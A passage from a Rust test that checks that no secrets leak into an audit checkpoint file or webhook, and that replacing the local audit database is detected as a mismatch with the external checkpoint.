    // Confirm zero secrets, phantoms, or HMAC secrets in checkpoint file or webhook
    assert!(!file_text.contains(REAL));
    assert!(!file_text.contains(&phantom));
    assert!(!file_text.contains(HMAC_SECRET));
    let wh_all = received_wh.lock().expect("lock").join("\n");
    assert!(wh_all.contains("\"checkpoint\""));
    assert!(!wh_all.contains(REAL));
    assert!(!wh_all.contains(&phantom));
    assert!(!wh_all.contains(HMAC_SECRET));

    // Simulate post-hoc truncation/replacement of local audit.sqlite -> local tip mismatches external checkpoint!
    let db_path = audit_path(&home);
    std::fs::remove_file(&db_path).expect("remove audit db");
    let replaced = Audit::open(&db_path).expect("recreate audit db");
    replaced
        .append("init", &json!({ "ok": true }))
        .expect("fresh init");
    let new_cp = replaced.checkpoint("check").expect("new cp");
    assert!(
        new_cp.seq < recorded_seq && new_cp.tip_hash != recorded_tip,
        "truncated/replaced SQLite ledger must mismatch external checkpoint"
    );

    wh_srv.abort();
    guard.kill();
}
